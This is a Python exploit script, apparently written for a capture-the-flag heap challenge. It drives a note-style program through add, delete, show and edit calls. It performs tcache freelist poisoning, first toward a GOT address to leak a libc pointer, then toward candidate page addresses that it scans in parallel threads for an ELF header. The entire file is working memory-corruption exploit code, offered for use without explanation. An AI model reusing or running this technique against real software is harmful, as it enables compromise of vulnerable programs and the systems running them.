import sys,struct,re,concurrent.futures
sys.path.insert(0,'.')
from raw import C
from exploit_lib import dump,u64,p64

def one(k):
    try:
        c=C(); sz=32
        # poison #1 -> GOT 0x404040 to leak a libc pointer
        c.add(0,sz,b'A'*sz); c.add(1,sz,b'B'*sz)
        c.delete(0); c.delete(1)
        d0=dump(c.show(0)); d1=dump(c.show(1))
        m0=u64(d0); m1=u64(d1); key=u64(d1,8)
        c.edit(1,p64(m0^0x404040)+p64(key))
        c.add(2,sz,b'Z'*sz)
        r=c.add(3,sz,b'X')
        if not r: return (k,None,'poison1')
        d=dump(c.show(3))
        P=(u64(d,0)&0xffffffffffffff00)|0x58
        cand=(P & ~0xfff)-k*0x1000
        # poison #2 -> candidate
        c.add(4,sz,b'C'*sz); c.add(5,sz,b'D'*sz)
        c.delete(4); c.delete(5)
        e0=dump(c.show(4)); e1=dump(c.show(5))
        n0=u64(e0); n1=u64(e1); k2=u64(e1,8)
        base0=n1^n0
        c.edit(5,p64(n0^cand)+p64(k2))
        c.add(6,sz,b'W'*sz)
        r=c.add(7,sz,b'X')
        if not r: return (k,hex(cand),'unmapped')
        d2=dump(c.show(7))
        if len(d2)<4: return (k,hex(cand),'short')
        if d2[1:4]==b'ELF':
            return (k,hex(cand),'FOUND',d2[:32].hex())
        return (k,hex(cand),'no')
    except Exception as ex:
        return (k,None,'err:'+str(ex)[:40])

if __name__=='__main__':
    start=int(sys.argv[1]); end=int(sys.argv[2]); workers=int(sys.argv[3]) if len(sys.argv)>3 else 16
    with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as ex:
        for res in ex.map(one,range(start,end)):
            if res[-1] in ('FOUND','unmapped') or (len(res)>3):
                print(res,flush=True)
